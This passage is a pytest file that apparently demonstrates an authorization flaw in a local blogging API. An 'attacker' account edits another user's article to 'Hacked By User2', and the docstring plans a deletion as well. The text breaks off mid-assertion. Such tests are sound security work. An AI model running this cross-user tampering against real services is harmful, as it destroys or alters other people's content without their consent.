```python
import pytest
import requests
import time
import uuid

BASE_URL = "http://localhost:3000/api"


def register_user(username, email, password):
    """Register a new user and return the token."""
    url = f"{BASE_URL}/users"
    payload = {
        "user": {
            "username": username,
            "email": email,
            "password": password
        }
    }
    response = requests.post(url, json=payload)
    assert response.status_code == 201, f"User registration failed: {response.text}"
    data = response.json()
    assert "user" in data, "Response does not contain 'user' key"
    user = data["user"]
    assert "token" in user, "User response does not contain 'token'"
    return user["token"]


def create_article(token, title, description="Test description", body="Test body"):
    """Create an article and return the article object."""
    url = f"{BASE_URL}/articles"
    headers = {"Authorization": f"Token {token}"}
    payload = {
        "article": {
            "title": title,
            "description": description,
            "body": body
        }
    }
    response = requests.post(url, json=payload, headers=headers)
    assert response.status_code == 201, f"Article creation failed: {response.text}"
    data = response.json()
    # The response is unwrapped, so the article fields are at the top level
    assert "slug" in data, "Article response does not contain 'slug'"
    assert "title" in data, "Article response does not contain 'title'"
    return data


def get_article(slug):
    """Get an article by slug."""
    url = f"{BASE_URL}/articles/{slug}"
    response = requests.get(url)
    return response


def update_article(token, slug, title=None, description=None, body=None):
    """Update an article."""
    url = f"{BASE_URL}/articles/{slug}"
    headers = {"Authorization": f"Token {token}"}
    article_data = {}
    if title is not None:
        article_data["title"] = title
    if description is not None:
        article_data["description"] = description
    if body is not None:
        article_data["body"] = body
    payload = {"article": article_data}
    response = requests.put(url, json=payload, headers=headers)
    return response


def delete_article(token, slug):
    """Delete an article."""
    url = f"{BASE_URL}/articles/{slug}"
    headers = {"Authorization": f"Token {token}"}
    response = requests.delete(url, headers=headers)
    return response


def test_security_vulnerability_any_user_can_update_delete_any_article():
    """
    Test that demonstrates the security vulnerability where any authenticated user
    can update or delete any article, not just their own.
    
    Steps:
    1. Create user1 (owner1) and user2 (attacker1)
    2. User1 creates an article
    3. Verify article exists
    4. User2 (NOT the owner) PUTs the article with a new title
    5. Verify PUT response shows updated title
    6. GET article and verify title changed
    7. User1 creates a second article
    8. User2 (NOT the owner) DELETEs the second article
    9. Verify DELETE succeeds with status 200
    10. GET the deleted article and verify it returns 200 with empty object {}
    """
    # Generate unique identifiers to avoid conflicts
    unique_id = str(uuid.uuid4())[:8]
    
    # Step 1: Create user1 (owner)
    owner_username = f"owner1_{unique_id}"
    owner_email = f"owner1_{unique_id}@test.com"
    owner_password = "pass123"
    
    owner_token = register_user(owner_username, owner_email, owner_password)
    assert owner_token, "Owner token should not be empty"
    
    # Step 1: Create user2 (attacker)
    attacker_username = f"attacker1_{unique_id}"
    attacker_email = f"attacker1_{unique_id}@test.com"
    attacker_password = "pass123"
    
    attacker_token = register_user(attacker_username, attacker_email, attacker_password)
    assert attacker_token, "Attacker token should not be empty"
    
    # Step 2: User1 creates article with title 'Original Owner Article'
    article_title = "Original Owner Article"
    article = create_article(owner_token, article_title)
    
    # Verify article exists
    assert article["title"] == article_title, f"Article title mismatch: expected '{article_title}', got '{article['title']}'"
    assert "slug" in article, "Article should have a slug"
    article_slug = article["slug"]
    assert article_slug, "Article slug should not be empty"
    
    # Step 3: Verify article exists via GET
    get_response = get_article(article_slug)
    assert get_response.status_code == 200, f"GET article failed: {get_response.status_code}"
    get_data = get_response.json()
    assert "article" in get_data, "GET response should contain 'article' key"
    assert get_data["article"]["title"] == article_title, f"Article title mismatch after GET: expected '{article_title}', got '{get_data['article']['title']}'"
    
    # Step 4: User2 (NOT the owner) PUTs /api/articles/{slug} with title 'Hacked By User2'
    hacked_title = "Hacked By User2"
    put_response = update_article(attacker_token, article_slug, title=hacked_title)
    
    # Step 5: Verify PUT response shows updated title
    assert put_response.status_code == 200, f"PUT article failed: {put_response.status_code} - {put_response.text}"
    put_data = put_response.json()
    assert "article" in put_data, "PUT response should contain 'article' key"
    assert put_data["article"]["title"] == hacked_title, f"PUT response title mismatch: expected '{hacked_title}', got '{put_data['article']['title']}'"
    
    # Step 6: GET article and verify title changed
    get_response2 = get_article(article_slug)
    assert get_response2.status_code == 200, f"GET article after update failed: {get_response2.status_code}"
    get_data2 = get_response2.json()
    assert "article" in get_data2, "GET response should contain 'article
